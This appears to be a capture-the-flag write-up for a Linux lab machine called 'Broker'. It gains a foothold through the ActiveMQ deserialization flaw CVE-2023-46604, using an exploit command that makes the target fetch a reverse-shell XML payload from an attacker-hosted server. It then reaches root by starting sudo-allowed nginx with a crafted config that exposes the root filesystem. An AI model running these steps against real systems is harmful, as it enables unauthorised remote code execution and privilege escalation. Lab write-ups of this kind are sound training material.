# Broker

> **OS:** Linux
> **Difficulty:** [unverified]
> **Status:** Rooted

## TL;DR

ActiveMQ RCE (CVE-2023-46604) for foothold, then sudo-allowed `nginx` to expose root's filesystem and read the flag over HTTP.

## Recon

Nmap surfaced:

- **Port 22:** SSH
- **Port 80:** Nginx serving the ActiveMQ web console
- **Port 61616:** ActiveMQ OpenWire **5.15.15**

Web console accepted `admin:admin`.

## Foothold

**CVE-2023-46604** — ActiveMQ RCE via OpenWire deserialization.

1. Identified ActiveMQ 5.15.15 (vulnerable).
2. Built a malicious XML payload containing a reverse shell.
3. Triggered deserialization via OpenWire on 61616.
4. Got a shell as the `activemq` user.

```bash
# Build poc.xml with the reverse-shell payload
# Serve it via a local HTTP server
go run main.go -i 10.10.11.243 -p 61616 -u http://10.10.16.16:8001/poc.xml
```

## Privilege Escalation

```bash
sudo -l
# (ALL : ALL) NOPASSWD: /usr/sbin/nginx
```

Created a malicious nginx config (`/tmp/nginx.conf`) that exposes `/` over HTTP on a high port. Started nginx as root with that config:

```bash
sudo /usr/sbin/nginx -c /tmp/nginx.conf
curl http://127.0.0.1:1339/root/root.txt
```

Root flag dumped over HTTP — root filesystem was readable through the root-owned nginx process.

## Lessons learned

- Always check **exact version numbers** — version → CVE is your primary roadmap.
- Non-standard ports matter — ActiveMQ on 80/61616 is fingerprintable even without 8161 being open.
- Try default credentials first (`admin:admin`) — they cost nothing and frequently work.
